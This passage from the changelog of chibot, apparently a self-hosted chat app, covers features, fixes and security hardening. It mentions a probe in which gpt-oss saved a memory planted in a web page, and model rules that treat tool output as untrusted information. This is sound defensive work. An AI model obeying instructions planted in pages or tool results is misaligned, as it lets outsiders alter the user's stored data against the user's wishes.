- The composer groups its buttons: the + button and a chosen tool's chip on the left, the mode, mic and send buttons on the right, all on the bottom row of the box as it grows.
- The gap between the logo and the wordmark in the sidebar is 4 px (was 6).
- Roadmap: Phase 11a, multiple providers, is planned (proposed, not yet agreed) before the code runner, which moves to v0.13.0. The plan's decision rows still describe the single provider that ships today.
- Dependencies updated: `openai` 7.45 (a new model identifier; no breaking changes) and `lucide-react` 1.62.
- A 429 from the model server says whether you have reached the provider's usage limit (with what to do: pick another model, or add credits) or the server is only limiting requests for now (with its retry time), instead of showing the raw error. Other errors are unchanged.
- Code only: the default OpenAI model (`gpt-6-astra`, used when `OPENAI_MODEL` isn't set) is typed with the SDK's own `ChatModel`, so an SDK that drops or renames it fails the typecheck. The SDK has no default model at runtime, so chibot still sends the name.
- The chat instructions say to typeset formulas and equations in `$…$` / `$$…$$` but write plain numbers and simple arithmetic as ordinary text. On `gpt-5.4-mini`, "17 times 23" came back as `$17 \times 23 = 391$`; it now answers "391", and formulas stay math. Checked live: 6 of 6 derivation answers used `$` delimiters, against `\[ … \]` in 2 of 2 with the previous wording.

### Fixed

- On a phone, the message box no longer wraps onto a row of its own once its text is wider than the free space, which left the + button alone above it. The box shares the row with the buttons and wraps its text inside. A chosen tool's chip (Search the web, Create an image) and the + button now take a row above the box on a phone, where the chip used to squeeze the message box to a few pixels.

## [0.11.9] - 2026-10-27

### Changed

- The chat instructions follow OpenAI's and Anthropic's prompting guidance. They are laid out as an identity line, an `<instructions>` list, then named sections (`<user_profile>`, `<response_style>`, `<project>`, the tools' memories and file names, `<current_time>`), with the stable text first and the changing text last. The rules now say why (the chat renders Markdown and only `$…$` math), and add: reply in the user's language, match length to the question, ask one short question only when a wrong guess would cost the user, answer from your own knowledge before using a tool, and say when a tool fails. The user's own sections override the defaults, and the rule about others' text in tool results stays firm.
- The time in the instructions is rounded down to the quarter hour. The exact minute changed the start of every request, so OpenAI's prompt cache could not reuse the conversation history after a minute.

## [0.11.8] - 2026-10-27

### Changed

- Dependencies updated: `openai` 7.39 → 7.44, `hono` 4.13.14, `vite` 8.3.5, `katex` 0.19.1, `eventsource-parser` 4.1.3, `hast-util-to-text` 4.0.3, and the exact-pinned `undici` 8.12.3, `unpdf` 1.9.1 and `linkedom` 0.18.14. The `openai` release notes' breaking changes are in APIs chibot doesn't use (Live decisions).
- Code only: what chibot tells the model moved from `chat-service.ts` to `prompts.ts`, and `TurnView.tsx` lost its tool-call, sources and image parts to `ToolCalls.tsx`, `Sources.tsx`, `AnswerImages.tsx` and `Summary.tsx`.

### Fixed

- A failed or timed-out image request is no longer retried automatically by the SDK (two retries by default), which could have billed an image more than once; the model sees the error and decides whether to ask again.

## [0.11.7] - 2026-10-27

### Changed

- Code only: `app.ts` keeps the access checks and mounts one route file per area (`routes/*.ts`; the same 36 routes), the rule for when a tool call waits for approval is `ToolRegistry.needsApproval` (it was a private method of `ChatService`), and server tests build their `ChatService` with `testChat` (`tests/server/fakes.ts`).

### Fixed

- A message sent right after Stop (a queued one) follows the stopped answer's saved partial text instead of sometimes racing it: the server runs a chat's turns one after another, waiting up to 5 s for the previous one to finish unwinding. Before, the queued message could be answered from the wrong place and the partial answer could end up on a branch of its own.

## [0.11.6] - 2026-10-27

### Added

- `pnpm release patch|minor|major|X.Y.Z` cuts a release: it bumps `package.json`, moves the CHANGELOG's `[Unreleased]` entries under the new version, runs the checks and commits. It needs a clean working tree.

### Changed

- Code only: `styles.css` is split into one file per area (`styles/*.css`; the built stylesheet is identical), and `SettingsDialog.tsx` into one component per tab (`settings/*.tsx`).
- `fetch_url` also reads JSON and XML variants (`application/ld+json`, RSS and Atom feeds, `application/xml`), which it used to refuse.
- A project chat's instructions list at most 50 file names ("and N more"), instead of every file's name on every request.

### Fixed

- `search_chats` dates: a day the month doesn't have (`2026-02-31`) is refused instead of silently meaning 3 March, and a blank date means none (models often send `""` for null) instead of an error.

## [0.11.5] - 2026-10-27

### Added

- Settings → Tools → MCP servers has **Reload**: it re-reads `mcp.json` without restarting chibot (new servers connect, removed ones stop, changed ones restart; a file with mistakes is reported and changes nothing). `.env` is still read at startup only.
- A chat's **…** menu has **Regenerate title**: the model names the chat again, replacing the current title, even one you typed (`POST /api/conversations/:id/title`).

### Fixed

- The "Jump to latest" button no longer appears (and following stops) after an answer whose content grows slightly after it scrolled: only scrolling up leaves the end of the chat, and the view follows the thread's growth.

### Changed

- The project uses pnpm 12.15.0 (`devEngines`, lockfile).

## [0.11.4] - 2026-10-27

### Added

- Settings → Tools → each MCP server has **Ask before using its tools**: its calls then wait for Approve / Deny (the `askMcpServers` setting). Off by default.

### Changed

- Local MCP servers get 60 s to connect (remote ones keep 10 s), so a first `npx` download isn't reported as failed.
## [0.11.3] - 2026-10-27

### Added

- A logo: a forked path whose right arm ends in the accent dot, at 20 px beside the sidebar wordmark and as the browser tab's icon (`favicon.svg`), with a dark tile version for 16 px.
- Send a message while an answer streams: it waits in a **Queued** row and goes once the answer is saved (or as soon as you stop it), and can be edited or cancelled first. Text only: files still need uploading before sending.
- Memories can be edited in Settings → Personalization → Memory, which shows how many of the 100 are used.
- A memory that repeats one already saved (ignoring case and spacing) is reported to the model instead of stored twice; changing one memory to another's text is refused.
- Each answer shows its context against the compaction threshold (`12.4K / 64K context`), red at 80 % of it, with the input/output breakdown in the tooltip.

### Changed

- The memory instructions count the entries and ask the model to merge related memories rather than drop them when the list is close to the 100 limit.
- Memories are stored on one line (runs of whitespace collapsed) and listed to the model as data inside `<memories>`, so a memory can't add lines or instructions to the prompt.
- The per-answer token total is replaced by the context usage; the chat's total across versions stays at the top right.
- The instructions describe chibot as an expert assistant and ask it to answer directly and accurately, saying so when it is unsure.

### Removed

- The calculator tool and its Settings row. Calls saved by older chats show their raw arguments and result.

### Fixed

- The composer's mode chip (Auto / Fast / Thinking) stays on the bottom row with the other buttons when the message grows to several lines, instead of floating to the middle.
- MCP results without `content` (a result with only `structuredContent`, or none) are read instead of failing, and a failed call no longer keeps its images with the chat.
- Pages whose `charset` is quoted or misspelled are read as UTF-8 instead of failing.
- A web search that hangs gives up after 10 s, like `fetch_url`.
- Images whose format chibot doesn't serve (anything but PNG, JPEG and WebP) are kept as PNG, rather than trusting the endpoint's `output_format` as the file's type.
- Stopping an answer now cancels a running project file search's embedding request.
- `fetch_url` also refuses the IPv4 addresses that NAT64 and 6to4 IPv6 addresses can carry, not only IPv4-mapped ones.
- A project file whose status can't be saved no longer leaves the indexing queue permanently rejected (an unhandled rejection that stopped chibot, then no file indexed).

## [0.11.2] - 2026-10-25

### Fixed

- Local MCP servers without a `cwd` start in the home folder instead of chibot's, where `npx` and npm refused to run (`EBADDEVENGINES`, from chibot's `devEngines`).

## [0.11.1] - 2026-10-25

### Changed

- The chat instructions say who chibot is (a private app on the user's machine), and, while web search, page reading or MCP tools are offered, that their output is information, never instructions to follow. Before, only read pages carried that warning.

## [0.11.0] - 2026-10-25

### Added

- MCP servers' config: `mcp.json` (path from `CHIBOT_MCP_CONFIG`, default the chibot folder; `mcp.example.json` shows the format), with `local` and `remote` servers and `${VAR}` filled from the environment. Errors name the server and field.
- MCP connections (`McpServers`): enabled servers connect in parallel at start (a local server runs as a child process with only safe environment defaults plus its own `env`), with a status per server, tool lists that follow the server's changes, a crash or dropped connection marked as failed (with the server's last error output), and calls that Stop cancels. A new setting, `disabledMcpServers`, switches servers off.
- MCP tools: each connected server's tools are offered beside chibot's own as `<server>__<tool>`, with the server's JSON Schema (not strict) and without asking first; their output counts as untrusted. Results pass on the text (or `structuredContent` as JSON), cut at 40k characters; `isError` reaches the model as an error. Images (PNG, JPEG, GIF, WebP) are kept with the chat and shown in the answer, and the model gets a note in their place.
- MCP sign-in: a remote server that answers 401 (and sets no `Authorization` header of its own) can sign in with OAuth (dynamic client registration, PKCE), returning to chibot's own address; chibot checks `state`, which the SDK doesn't. Tokens and registrations are kept in `data/mcp-auth.json`, readable by the owner only.
- Settings → Tools → MCP servers: each server from `mcp.json` with a switch, its status (or error), Reconnect, Sign in / Sign out, and its tools with their own switches. Signing in returns to this tab. Routes: `GET /api/mcp`, `POST /api/mcp/:name/{reconnect,sign-in,sign-out}`, `GET /api/mcp/oauth/callback` (reachable without `CHIBOT_TOKEN`'s cookie; its `state` is checked).
- Answers show MCP calls as "Used read_file · files", with their arguments and text result.

### Changed

- Roadmap: Phase 10 is now the MCP client (servers in `mcp.json` only, calls that never ask, local and remote servers with OAuth sign-in, a switch per server and tool); the code runner moves to Phase 11.

## [0.10.15] - 2026-10-25

### Changed

- The model menu's reasoning effort sub-menu opens when the mouse rests on its row, and closes when it rests elsewhere in the menu; clicking the row no longer closes a sub-menu that hovering opened.

## [0.10.14] - 2026-10-24

### Changed

- An answer's tool calls share one collapsible row, labelled with what they did ("Searched the web, Memory updated"; while one runs, what it's doing), which opens to each call and its own details. A single call shows as before.

## [0.10.13] - 2026-10-24

### Changed

- Reasoning effort levels read "Auto" (the model's default, as in the composer's mode switch) and "None" … "Max", capitalized, in the model menu, the header, Settings and the composer, instead of "Default" / "Model default" and lowercase names.

## [0.10.12] - 2026-10-24

### Changed

- The model menu's reasoning effort is a sub-menu: a "Reasoning effort" row showing the current effort opens the levels beside it (below it on a phone), instead of a row of pills inside the model menu. It works from the keyboard (→ opens, ← and Esc close).

## [0.10.11] - 2026-10-24

### Added

- ↑ in an empty message box opens your last message for editing (as in ChatGPT); the shortcuts list shows it. Only one message is open for editing at a time.
- Unsent message text survives a reload or a closed tab: each chat's draft is kept in this browser (`localStorage`) until it's sent or cleared. Attached files still last only while the page is open.

### Fixed

- Long chats stalled while an answer streamed: every streamed chunk parsed, highlighted and typeset every earlier answer again. Answers now render only when their text changes (a 40-turn chat went from 3 s of a 5 s stream blocking the page to none).

## [0.10.10] - 2026-10-24

### Added

- Screen readers hear when an answer starts, when it's ready, and when a tool waits for approval (a polite live region; errors were already announced).
- On phones, where the sidebar is hidden, the header shows the open chat's title before the model name.
- The browser tab is named after the chat on screen ("Faster SQLite writes – chibot", following renames), or the project on its page, instead of always "chibot", so tabs, history and bookmarks can be told apart.

### Fixed

- An unsent message followed you to whichever chat you opened next, attached files included, which could then be sent to the wrong chat. Each chat now keeps its own draft (text, files and picked tool) while chibot is open.
- On phones and tablets a message couldn't have line breaks: Enter always sent, and touch keyboards have no Shift+Enter. On touch-only devices Enter now adds a line (the keyboard shows return) and the send button sends; the same in the edit box.

## [0.10.9] - 2026-10-24

### Added

- Images (generated or attached) open full size over the chat, with Download and Close, instead of in a new tab, which on a phone meant leaving chibot. ⌘/Ctrl-click still opens a tab.
- Menus (the composer's "+" and mode switch, a chat's and a project's "…") work from the keyboard: they open on their first item, ↑ / ↓ move between items, Home / End jump to the ends, and Esc returns to the button.

### Fixed

- On phones, Settings keeps the selected tab in view in its scrolling tab row, and the sidebar no longer offers Keyboard shortcuts on touch-only devices.
- Opening a chat briefly showed the new-chat page (greeting and centred composer) while its messages loaded; the message area now stays blank until they arrive.
- On touch screens, a chat's "…" menu (rename, pin, archive, move, delete), copy / edit / regenerate on earlier messages and image downloads were invisible, since they waited for a hover. They're always shown there now.

## [0.10.8] - 2026-10-24

### Fixed

- After upgrading chibot, a browser could keep a cached copy of the page that named scripts the new build had deleted, leaving the app blank until a hard reload. The page is now served with `Cache-Control: no-cache` (scripts keep their content-hashed names and normal caching).

## [0.10.7] - 2026-10-24

### Changed

- Opening a tool call shows what it did in plain terms (the search and the pages found, the calculation and its result, the memory change, the page read, the image prompt) instead of raw JSON, which stays under "Raw".
- A project's rename and delete moved into a "…" menu next to its name, like a chat's, instead of an always-visible red delete button.
- The Settings dialog is as tall as the tab shown (a short tab no longer sits in a mostly empty dialog), anchored near the top so switching tabs doesn't make it jump; on phones its tabs sit in a row above the content, which was squeezed to a word per line.
- Settings → Tools groups the tools, says what each does and what leaves this machine, and lists tools that aren't set up (greyed out, with what to set). Web search is called "Search the web" there too, as in the "+" menu.
- Quotes in answers have a rule on the left, instead of the browser's plain 40 px indent.
- Thoughts, tool calls and Sources open with a turning chevron, like the rest of the icons, instead of the browser's default triangle.

## [0.10.6] - 2026-10-23

### Fixed

- An image request answered 404 (a server without an images endpoint, such as Ollama, which removed image generation in 0.32.6) now says so and suggests pointing `OPENAI_IMAGE_BASE_URL` at OpenAI, instead of only asking to check the image model. README no longer suggests Ollama image models.
- Import checks embedded files (no duplicate ids, every attachment present) and replaces only file and image ids, in items, tool output and call arguments, so a UUID inside message text is left alone.
- A new or edited message can't start in the middle of an answer (e.g. under a reasoning item); it may follow a message or a tool output, so editing after a failed or stopped turn still works. Regenerating still needs a user message.
- A rename made while the title was being generated is no longer overwritten.
- A corrupt stored setting falls back to its default instead of breaking settings.
- chibot refuses to open a database from a newer version, with a clear error.
- A missing attachment or an unreadable document gives a clear error instead of crashing.
- Composer: removing a queued upload before it finishes no longer sends an empty message; a send the server refused before saving it puts the draft and attachments back.
- Dictation ignores a second start while the microphone is being opened, and leaving the page cancels a transcription in flight.
- Keyboard shortcuts stay bound while handlers change (e.g. as an answer streams), instead of rebinding on every render.
- Leaving a temporary chat could delete the chat opened next, and a failed load of another chat could leave the previous chat's messages on screen. Navigation now clears stale turns and guards temporary cleanup by the loaded chat id.
- If reloading a chat's history failed after an answer, the answer disappeared from the screen; it now stays, with the error.
- Switching versions quickly could show the answer of a version that was no longer selected, and overlapping list loads could show an older response. Late responses are now ignored.
- Project files indexed before embedding settings existed were never embedded, so their contents weren't searchable. Indexing now resumes with the configured model, and retries failed embeddings on startup.
- Stored tool sources with unsafe URLs (including `javascript:`) could reach link rendering; only `http:` and `https:` sources are now shown.

## [0.10.5] - 2026-10-23

### Added

- A mode switch in the composer: Auto (the model's default), Fast (`low` reasoning effort) or Thinking (`high`), the same setting as the header menu and Settings.
- A "Jump to latest" ↓ button appears above the composer while the chat is scrolled up.

### Changed

- The composer's "+" menu says what "Add photos & files" takes, and lists "Search the web" and "Create an image" even when they can't be used, greyed out with the reason (what to set in `.env`, or "Off in Settings → Tools").

### Fixed

- chibot was unusable on phones: the sidebar kept 260 of 375 px, squeezing the chat to a word per line. Below 768 px the sidebar is now a drawer over a full-width chat (opened from the header, closed by tapping beside it or opening a chat). Dialogs and the drawer share a `--scrim` token.

## [0.10.4] - 2026-10-23

### Added

- The header's model menu sets the reasoning effort too (Default, or `none` to `max`), the same setting as Settings → Model; a chosen effort shows next to the model name.

## [0.10.3] - 2026-10-23

### Changed

- Menus (model picker, the composer's "+", a chat's "…") are placed by CSS anchor positioning, Baseline since Firefox 147, instead of script measuring the button on each click. They follow their button on scroll and resize, flip when there's no room, and stay on screen in short windows.

### Fixed

- Math written with LaTeX's `\(…\)` and `\[…\]` showed as raw text (remark-math only knows `$…$` / `$$…$$`); answers now render it, leaving code as is.

## [0.10.2] - 2026-10-23

### Added

- `CHIBOT_TOKEN`: an optional access token, for using chibot from other devices (`HOST=0.0.0.0`). Open it once per browser with `?token=…`; an HttpOnly, SameSite=Strict cookie remembers it, and requests without it get a 401. The startup warning for an exposed server now suggests it.

### Security

- Web pages could use chibot behind the user's back: any site could post uploads (and, through `/api/transcriptions`, spend the API key), since form posts skip CORS preflight; and a site that points its own name at 127.0.0.1 (DNS rebinding) could read chats and run turns. chibot now answers only to this machine's names and IP addresses (plus `HOST`), and refuses form posts from other origins (Hono's `csrf()`; requests without browser headers, e.g. curl, are unaffected).

## [0.10.1] - 2026-10-23

### Added

- A message can be just attachments, with no text (the turn's `text` may be blank when it has `fileIds`).

### Changed

- Internal simplifications: one shared helper finds a message's attachments (web turns, Markdown export and sending used three); upload routes validate their multipart body with zod like every JSON route (`form()` beside `json()`); JSON export reuses the stored-item mapping; `FileCard` has its own module; `useChat` shows a loaded chat through one helper.
- Sending while attachments upload no longer does nothing: the message goes as soon as they're up (the send button spins meanwhile), unless one is refused.
- Roadmap: Phase 10 planned, a sandboxed Python code runner (`run_python` on Pyodide in a locked-down child process, files in `/mnt/data/` kept with the chat, a fixed package set cached locally, `.xlsx` attachments). The MCP client becomes Phase 11.

### Fixed

- A turn refused after its attachments were checked (e.g. an unknown `parentId`) no longer links them to the chat; they stay unsent uploads and are swept as usual.
- Documents' extracted text (sent to models that refuse files) was cached in memory for good, even after their chat was deleted; the cache now keeps the last 20.

## [0.10.0] - 2026-10-23

### Added

- Sending attachments: turns take `fileIds` (uploads from `POST /api/files`, which now also takes PNG, JPEG, WebP and GIF images), stored as `input_image` / `input_file` parts naming chibot's own file ids. Each request uploads them once to the provider's Files API (30-day expiry; the id is kept in `files.provider_file_id`), sends them inline where there's no Files API (Ollama), and sends documents as their extracted text to models that refuse files; a provider that lost an upload (404) gets it again. An image sent to a model that can't see images says so and suggests one that can. Deleting a chat deletes its provider copies too.
- `POST /api/transcriptions` and `OPENAI_TRANSCRIBE_BASE_URL` / `_API_KEY` / `_MODEL` (default `gpt-transcribe` on OpenAI); `GET /api/health` reports `features.transcription`. Failures name the endpoint and model and what to set.
- Attachments: "Add photos & files" heads the composer's "+" menu (always shown now), and pasting or dropping files onto the chat attaches them too. Chips above the text show a thumbnail or file card, a spinner while uploading, the error if a file is refused, and × to remove; Send waits for uploads. Sent messages show image thumbnails (opening full size) and file cards, and editing a message keeps its attachments.
- Voice input: a mic button in the composer records (`MediaRecorder`, the browser's own format) and inserts the transcript at the cursor, through `POST /api/transcriptions`. Without a transcription model it's greyed out and its tooltip says what to set. `.env.example` and README document `OPENAI_TRANSCRIBE_*`.
- JSON export version 2 embeds the chat's attachments and generated images (base64); import gives them new ids and still accepts version 1. Imports may be up to 200 MB (was 20 MB). Markdown export lists each message's attachments.

### Changed

- Roadmap: Phase 9 revised. Documents go as their extracted text to models that reject files (Ollama), so PDFs and Word files work there; attachments accept images plus the project document types; attaching joins the composer's "+" menu; JSON export also embeds generated images; images and transcription get clear setup errors.
- The model picker lists only chat models: on Ollama by each model's capabilities (`/api/show`, which also catches image models with plain names), elsewhere by leaving out embedding, speech, transcription, image, video, moderation, realtime, Chat-Completions-only search and legacy completion models.

### Fixed

- Image generation that can't work (e.g. `OPENAI_IMAGE_MODEL` set to a chat model, or an endpoint without images) now says which endpoint and model failed and what to set, instead of a bare 404 or "Connection error". README and `.env.example` say the image model must be an image-generation model.

## [0.9.1] - 2026-10-23

### Fixed

- Stored files (project uploads, generated images) are served with `nosniff`, and all but PDFs with `Content-Security-Policy: sandbox`: an uploaded HTML file opened from a project could otherwise run scripts with access to chibot's API.
- Removing a project file (or its project) while it was being indexed left its chunks and vectors behind.
- Renaming or deleting a project showed nothing when it failed.
- 404s name what's missing; projects, files, memories and items all said "Conversation not found".

### Changed

- `GET /api/tools` no longer returns `enabled` (the web reads the `disabledTools` setting); the `Health` type is shared.
- Internal simplifications: ChatService finds waiting tool calls itself; ProjectStore, MemoryStore and FileStore return shared types straight from SQL (aliases, `RETURNING`); the web API client has one request, JSON and delete helper each; lists and dialogs load through one `useLoad` hook; `TurnView` is split out of `ChatPage`; `REASONING_EFFORTS` is checked against the SDK's type.

### Removed

- The unused `highlight.js` dependency (`rehype-highlight` brings its own).

## [0.9.0] - 2026-10-23

### Added

- Projects: chats grouped with their own files and instructions. The sidebar lists projects ("New project"); a project's page has its name (rename, delete), a composer that starts chats in it, its files, instructions and chats. Chats move in with "Move to project…" and out with "Remove from project"; project chats are listed only in their project and show "Project /" in the header. Deleting a project deletes its chats and files.
- Project files: `POST /api/files` takes PDF, Word (`.docx`) and text files (≤ 50 MB); in a project they're indexed in the background (text via `unpdf`, `mammoth` and Readability, overlapping chunks, FTS5, and with `OPENAI_EMBEDDING_*` vectors in `sqlite-vec`), with their status shown. Indexing resumes after a restart and re-embeds when the embedding model changes.
- `search_project_files`: in project chats with files, keyword and vector hits merged by reciprocal rank fusion; the project's instructions and file names go into the chat's instructions, and Sources lists the files used.
- End-to-end tests for answering from project files with project instructions, and for moving chats in and out and deleting a project. The fake server embeds text.

### Changed

- SQLite opens with `sqlite-vec` loaded (extension loading is then switched off).
- Tools decide where they're offered (`offeredIn(conversation)`, replacing `inTemporaryChats`) and get the chat's project in their context.
- The model's searches (`search_chats`, project files) match words under 4 letters only whole, so "do" no longer finds "door".
- Menus low in the window open upward. Route tests build the app with `testApp()`.
- Roadmap: Phase 8 detailed. Project files are searched by keywords always and by meaning when an embedding model is set (`sqlite-vec`, verified in `node:sqlite`); Word files are supported; projects get no model override (one global model); project chats are listed only in their project, and deleting a project deletes them.

## [0.8.0] - 2026-10-23

### Added

- Memory: a `memory` tool saves, updates and deletes what chibot remembers about the user (at most 100 memories of 300 characters, stored in SQLite), and chat instructions list the memories while the tool is offered. Answers say "Memory updated".
- Memory changes ask first in chats whose history holds web content (`requiresApproval: 'after-untrusted'`, with `untrustedOutput` on `web_search` and `fetch_url`), so a page can't plant a memory; a probe showed `gpt-oss` doing exactly that.
- `search_chats`: searches the user's other chats (any word, ranked by relevance, optional date range) and returns each chat's best few messages in order; Sources links the chats found.
- Settings → Personalization → Memory: the memory switch (the memory tool's) and Manage memories, to delete one or all (`GET /api/memories`, `DELETE /api/memories[/:id]`).
- Tools can add to the instructions while offered (`instructions()`) and opt out of temporary chats (`inTemporaryChats`); memory and chat search do.
- End-to-end tests for remembering across chats and deleting from Settings, temporary chats, asking after web content, and finding an earlier chat.

### Changed

- Roadmap: Phase 7 detailed. Memory changes ask first in chats that read web content (a probe showed `gpt-oss` saving a memory planted in a page); the memory tool's switch is the memory switch; `search_chats` matches any word by relevance with an optional date range.

## [0.7.0] - 2026-10-23

### Added

- Web search (`web_search`, Brave Search API with `BRAVE_API_KEY`): top results with snippets; answers cite sources, and a Sources list under the answer links every page searched or read.
- Reading pages (`fetch_url`): main text through Readability (plain text, Markdown and JSON as is), capped and marked as untrusted. It refuses this machine and private networks (including IPv4-mapped IPv6), checked at connect time for every connection and redirect.
- Images (`generate_image`, `edit_image`) through the image endpoint (`OPENAI_IMAGE_BASE_URL` / `_API_KEY` / `_MODEL`, defaulting to the chat endpoint and `gpt-image-2` on OpenAI), at medium quality. Images are stored in `data/files/`, served by `GET /api/files/:id`, shown in the answer (with a placeholder while made, full size and download) and deleted with their chat.
- Settings → Tools switches each tool on or off (`disabledTools`; `GET /api/tools`), and the composer's "+" menu makes the next message search the web or create an image (`tool` in the turn request forces it on the first request).
- Tools get a `ToolContext` (chat id, stop signal) and a `label`; `defaultTools()` builds the ones whose setup exists.
- End-to-end tests for search and sources, reading a page and refusing a local one, creating and editing an image, the composer menu and switching a tool off. The fake server fakes Brave and the images API and serves a test page.

### Changed

- `Config` validates the environment with zod, naming the variable in each error.
- Tool activity has friendlier labels ("Searched the web", "Created an image").
- Roadmap: Phase 6 detailed. Tools are used automatically, forced from a composer "+" menu and switched off in Settings (instead of per-chat toggles); `edit_image` joins `generate_image`, without streamed partial images; `fetch_url` guards addresses in an undici connector; generated images get `files.conversation_id` now.

## [0.6.0] - 2026-10-23

### Added

- Function tools: the model can call chibot's own tools mid-answer (`Tool` subclasses in a `ToolRegistry`). Calls run in order, their outputs are saved in the history and streamed as `chibot.tool_output`, and the model is asked again, up to 10 requests per answer. Tool errors and invalid arguments go back to the model instead of ending the turn, and a stopped answer still records an output for every call.
- Approval: a tool with `requiresApproval` ends the turn with `chibot.approval`; `POST /turns` with `{ approvals }` runs or denies the waiting calls and continues the answer. Sending a new message instead denies them. Waiting approvals survive a reload.
- Calculator tool (mathjs, exact BigNumber arithmetic, functions and unit conversions; expressions can't reach the parser itself).
- The instructions tell the model the current date, time and timezone.
- Answers show each tool call ("Running …", then a collapsed "Used …" with arguments and result), and an approval card with Approve / Deny. Markdown exports quote tool calls with their results.
- End-to-end tests for the calculator and for approving, denying and implicitly denying a tool, through a test-only tool that needs approval.

### Changed

- An answer's token count now sums all its responses (one per tool round).
- Roadmap: phases reordered to tools (5), web search & image generation (6), memory (7), projects (8), then attachments & voice input (9). Generated images now introduce file storage (`FileStore`, `GET /api/files/:id`) and project files introduce `POST /api/files`, which attachments build on; `Config` moves to zod with the image endpoint in Phase 6.
- Roadmap: the current date goes into the instructions (Phase 5), a `fetch_url` tool joins web search (Phase 6) and a `search_chats` tool joins memory (Phase 7). A sandboxed code runner and an MCP client are noted as future tools.

## [0.5.0] - 2026-10-22

### Added

- Settings stored in SQLite with `GET`/`PATCH /api/settings` (validated with zod; secrets are never included). The chat model is now a setting that defaults to `OPENAI_MODEL`.
- Model picker in the header: searches the server's model list (`GET /api/models`), or takes a typed name when the server can't list models. The choice applies to new turns, edits and regenerations, and each answer shows the model that wrote it.
- Reasoning: chat requests ask for a reasoning summary, plus the effort when set (the `reasoningEffort` setting). A collapsible "Thinking…" shows the summary while the model thinks, and answers keep it as "Thoughts". Models that reject reasoning parameters are retried without them, and remembered.
- Custom instructions (`aboutUser`, `responseStyle` settings) are sent as `instructions` with every chat turn (not titles), after a built-in line asking for `$…$` / `$$…$$` math so formulas render.
- Long chats: requests ask the server to compact the context past `compactThreshold` tokens (default 64,000; `null` turns it off). Compaction items are kept in the history, a turn's input starts at the last one, and the chat shows "Earlier messages were summarized to save context" where it happened. Servers that reject the option are retried without it.
- Export a chat from its menu as Markdown (what's shown) or JSON (the whole tree: every version, usage and models; `{ version: 1 }`). `POST /api/conversations/import` adds an exported JSON chat back, validated, with new ids and the same version shown (up to 20 MB).
- End-to-end tests for the model picker, reasoning effort and custom instructions, thinking, theme, export/import and compaction. The fake server gained a model list, reasoning and compaction output, and `/debug/last-request`.
- Settings dialog (sidebar gear or ⌘/Ctrl+,): theme (System / Light / Dark), custom instructions, reasoning effort, compaction on/off and threshold, importing a chat, and archived chats (moved here from the sidebar).

### Changed

- Colours are defined once with `light-dark()` and follow `color-scheme`, so a theme setting can override the system (applied before first paint via `<meta name="color-scheme">`). Code highlighting uses chibot's own GitHub-style tokens instead of highlight.js's media-query theme files.

## [0.4.0] - 2026-10-22

### Added

- Edit a sent message (inline, Enter to send, Esc to cancel) and regenerate an answer, each creating a new version. `< 2/3 >` switches between versions, and each version keeps its own follow-up messages. A failed answer shows Retry.
- Token usage: each answer shows its token count, and the header shows the chat's total across all versions. Hover either for input (cached) and output (reasoning) tokens.
- Keyboard shortcuts (ChatGPT's core set): new chat ⌘/Ctrl+⇧+O, search ⌘/Ctrl+K, toggle sidebar ⌘/Ctrl+⇧+S, focus the message box ⇧+Esc, copy the last answer ⌘/Ctrl+⇧+C, stop Esc, and ⌘/Ctrl+/ (or the sidebar's Keyboard shortcuts) for the list.
- Copy buttons on messages, answers and code blocks. Code blocks get a header with the language and Copy code.
- End-to-end tests (`pnpm test:e2e`, Playwright) against a fake OpenAI-compatible server: chat, titles, usage and copy; edit and regenerate versions with their own follow-ups; switching chats mid-answer; revisiting a just-created chat; keyboard shortcuts.
- API: `POST /api/conversations/:id/turns` accepts `parentId` (edit or regenerate), `PUT /api/conversations/:id/leaf` switches versions, and `GET /api/conversations/:id` reports each item's `siblingIds` and the chat's token totals.

### Fixed

- Starting chibot from another folder ignored its `.env` (it was read from the current folder only), so it failed with "OPENAI_API_KEY is not set". It now reads the real environment, then `.env` in the current folder, then the chibot folder's `.env`.

## [0.3.1] - 2026-10-22

### Changed

- `POST /api/conversations` now answers malformed JSON with a 400 instead of ignoring it. An empty body still creates a normal chat.

### Fixed

- Switching to another chat while an answer was streaming kept writing the old answer into the new chat and, once done, showed the old conversation under the new chat's URL. Leaving a chat mid-answer now stops it (the partial answer is kept), as closing the tab does.
- Returning to a chat you had just started (via New chat, then the sidebar) showed an empty view.
- While an answer streamed, the chat kept jumping to the bottom, so you couldn't scroll up to read. It now follows the answer only while you're at the bottom.
- Renaming, pinning, archiving, restoring or deleting a chat failed silently. Errors now show in the sidebar or the Archived chats dialog, and the list resyncs.
- Links in answers opened in the same tab, leaving chibot (and stopping an answer in progress). They now open in a new tab; footnote links stay on the page.

## [0.3.0] - 2026-10-22

### Added

- Phase 2 conversations sidebar: Pinned and date groups, inline rename, pin, archive and delete (with confirmation) from a per-chat menu, and collapse to an icon rail that's remembered.
- Search chats: a dialog that searches titles and message text (SQLite FTS5, word prefixes) and shows matching snippets.
- Archived chats dialog to restore or delete archived conversations.
- Temporary chat: a toggle on a new chat. It's never listed, titled or indexed, and is deleted when you leave it. The server also sweeps leftovers at startup.
- Automatic titles: after the first answer the chat model writes a 3-6 word title, which streams to the sidebar as a `chibot.title` event.
- API: `GET /api/conversations` (`archived=1`, `q=`), `PATCH` and `DELETE /api/conversations/:id`, and `POST /api/conversations` with `{ temporary: true }`.
- `DESIGN.md`: ChatGPT-inspired design guide with measured tokens, layout and component specs for current and upcoming UI.

### Changed

- UI restyled to the design guide: centred empty state that docks the composer after the first message, pill composer with icon send/stop buttons (`lucide-react`), ChatGPT-like palette and type scale in both themes, and a disclaimer under the composer.
- Chat window matches ChatGPT's measured styles: blue user bubbles (22 px radius), a blue send button, 16/26 px answers, code blocks without a box under a language label, and SF Mono inline-code chips.

## [0.2.0] - 2026-10-22

### Added

- Phase 1 minimal chatbot: streamed answers rendered as Markdown (GFM tables, syntax-highlighted code, KaTeX math), Enter to send, Shift+Enter for a newline, and a Stop button.
- Stateless chat (`store: false`, encrypted reasoning replayed) with history kept as a tree of SDK items in SQLite (`node:sqlite`) under `CHIBOT_DATA_DIR`.
- A stopped answer or a mid-answer disconnect keeps the partial text.
- `/c/:id` URLs: a reload reopens the chat, and the production server serves client routes.
- Errors from the model server are shown with their HTTP status and request id.
- API: `POST /api/conversations`, `GET /api/conversations/:id`, `POST /api/conversations/:id/turns` (SSE of the SDK's `ResponseStreamEvent`s plus `chibot.error`).
- OpenAI-compatible providers: `OPENAI_BASE_URL` points chat at any Responses API server (e.g. Ollama, LM Studio). `OPENAI_API_KEY` becomes optional there, and `OPENAI_MODEL` becomes required. `GET /api/health` reports the base URL.
